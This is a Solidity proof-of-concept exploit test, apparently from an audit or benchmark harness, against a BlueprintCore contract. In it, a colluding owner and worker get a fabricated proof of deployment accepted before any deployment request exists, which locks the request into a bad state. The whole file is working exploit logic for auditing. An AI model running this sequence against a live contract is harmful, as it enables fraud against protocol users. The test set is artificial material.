// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../src/BlueprintCore.sol";

contract Exploit_306_L05_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attackerOwner = address(0xB0B);
        address attackerWorker = address(0xCAFE);
        _attacker(attackerOwner);
        _attacker(attackerWorker);
        _protocol(address(blueprint));

        bytes32 pid = keccak256("collusion-project");
        string memory prop = "base64Proposal";
        string memory url = "https://example.com";

        vm.prank(attackerOwner);
        bytes32 reqId = blueprint.createProjectIDAndPrivateDeploymentRequest(pid, prop, attackerWorker, url);

        // Worker submits a fabricated proof before any submitDeploymentRequest call.
        vm.prank(attackerWorker);
        blueprint.submitProofOfDeployment(pid, reqId, "fabricated-proof");

        (BlueprintCore.Status st, ) = blueprint.requestDeploymentStatus(reqId);
        assertEq(uint256(st), uint256(BlueprintCore.Status.GeneratedProof), "fabricated proof not accepted");
        assertEq(blueprint.getDeploymentProof(reqId), "fabricated-proof", "fabricated proof not stored");

        // Owner's later submitDeploymentRequest is blocked by the premature proof.
        vm.prank(attackerOwner);
        vm.expectRevert();
        blueprint.submitDeploymentRequest(pid, reqId);

        // Worker cannot submit a second proof.
        vm.prank(attackerWorker);
        vm.expectRevert();
        blueprint.submitProofOfDeployment(pid, reqId, "second-proof");
    }
}
